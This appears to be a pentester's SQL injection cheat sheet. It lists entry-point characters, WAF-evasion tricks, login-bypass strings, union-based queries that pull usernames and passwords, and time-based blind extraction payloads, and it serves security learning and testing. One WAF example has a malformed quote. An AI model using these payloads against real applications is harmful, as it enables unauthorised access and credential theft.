# SQL Injection

- Injecting arbitrary SQL into a query being run by the application
- Due to user input that is not sanitised before being executed as part of a SQL query

## Discovery

- Determine what you are injecting into 
  - SELECT
  - INSERT INTO
  - DELETE FROM
- Inject Strings that cause an error
  - '
  - )'
- Try and get math to work
  - =100-5
- Vulnerability can be inferred (nothing or something not being returned)
  - Can be a HTTP error Code (200 vs 400 vs 302 etc)
  - Can be visible (a SQL error returned in response)
- Make sure it is the injection string causing the error. It could also be because the field is expecting a certain value/type or a WAF response
  - '  vs \\'
  - @@versionz vs @@version
  - sleep(5) vs slep(5)
- Try Boolean Statements
  - 1234 or 2 LIKE 2'
  - 1234 or 2 LIKE 1'

### Entry Point Chars

```
'
%27
''
#
%23
;
%3B
)
*
1 or 1=1
1' or 1=1
1" or 1=1
1 and 1=2
```

### WAF

- WAF may be in place 
- Lots Possible bypasses
  - Remove spaces
  - Use comments for whitespace
  - Change case
  - Use 44737883=44737883 instead of 1=1
  - Use different operators 

#### WAF Blocks Comma

- Use OFFSET, FROM or JOIN

  ```
  LIMIT 1 OFFSET 0
  SUBSTR('SQL; FROM 1 FOR 1).
  UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
  ```

  

#### WAF Blocks Equal

- Use LIKE, NOT IN, IN

```
?id=1 and substring(version(),1,1)like(5)
?id=1 and substring(version(),1,1)not in(4,3)
?id=1 and substring(version(),1,1)in(4,3)
```

## Database Identification

### Concatenation

```
'foo'||'bar' #oracle,Postgresql
'foo'+'bar' #MSSQL
'foo' 'bar' #mysql
```

### Comments

```
-- #oracle,mssql,Postgresql
/*blah*/ #mssql,mysql,postgresql
# #mysql
-- #mysql (space after the dashes)


```

### DB Version

```
SELECT banner FROM v$version #oracle
SELECT version FROM v$instance #oracle
SELECT @@version #MSSQL, MYSQL
SELECT version() #postgresql
```

### Time

```
dbms_pipe.receive_message(('a'),10 #oracle
WAITFOR DELAY '0:0:10' #mssql
SELECT pg_sleep(10) #postgresql
SELECT sleep(10) #mysql
```

## Attacks

### Bypassing Login Screens

```
user' --
user ' #
user '/*
' or 1=1--
' or 1=1#
' or 1=1/*
') or '1'='1--
') or ('1'='1--
or true--
" or true --
") or true --
or 2 like 2
```

### Union Based

- Lets you execute one or more additional select queries and append the results to the original query 

```
SELECT a,b,c FROM table UNION SELECT d,e FROM other
```

- Must have the same number of columns 
- Data types must match 
- In ORACLE every SELECT must include a FROM attribute

```
' UNION SELECT NULL FROM DUAL--
```

#### How many columns?

- Increment ORDER BY clause to find the column index when an error occurs telling you you are out of range 

```
' ORDER BY 1--
...
' ORDER BY 20
```

- Use UNION SELECT with NULL values until an error occurs telling you there are too many columns etc. 

```
' UNION SELECT NULL --
' UNION SELECT NULL,NULL --
...
' UNION SELECT NULL,NULL,NULL,NULL,NULL --

```

- Once you know how many rows enter data to determine the data type of the column
- Check for errors that indicate if the data type is incorrect 

```
' UNION SELECT 'a',NULL,NULL,NULL--
```

- Then begin to retrieve information from the database

```
'UNION SELECT @@version,1 --
'UNION SELECT null, table_name from information_schema.tables#
'UNION SELECT null, column_name from information_schema.columns where table_name='users'#
' UNION SELECT username,password FROM users--
```

- CONCAT can be used where you only have one column of string type 

```
'UNION SELECT null, CONCAT(user,0x0a,password) from users #
' UNION SELECT username || '~' || password from creds--
```

### Blind

- You won't always get the DB contents in the response
- Often have to infer errors or subtle differences in the page 
  - A message appearing vs not appearing etc
- Boolean - one response for true, one response for false
- Time - page returns when false, sleeps when true 
- First step is to to determine the true or false responses and save these in repeater tabs
- Extract one letter from a vlue using SUBSTRING

#### Substring

```
SUBSTRING(version(),1,1)='L'
```

- This will extract the first character from the database version and compare it to L. If it is L you get the true condition, otherwise the false 
- The first 1 is which letter from the string to extract
- The second 1 is how many characters we are extracting 
- I like to use cluster bomb
  - Put one fuzz point on the character number
  - One on the Character
  - Run attack
  - Order by length, then on payload option 1 
  - The whole version string should be retrieved 

#### Time Based 

```
a'if (ascii(lower(substring((user),1,1)))=FUZZPOINT)waitfor delay '00:00:10'--
```

- Set a fuzzpoint 
- Set the Fuzzlist to be ASCII codes
- Will get a 10 second delay when the ASCII code matches the first character of the user
- Then enumerate the first 1 to check for the second character and so on



### Resources

<https://portswigger.net/web-security/sql-injection/union-attacks>

[https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection#polyglot-injection-multicontext](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL Injection#polyglot-injection-multicontext)

<https://www.netsparker.com/blog/web-security/sql-injection-cheat-sheet/#UnionInjections>

<https://gerbenjavado.com/manual-sql-injection-discovery-tips/>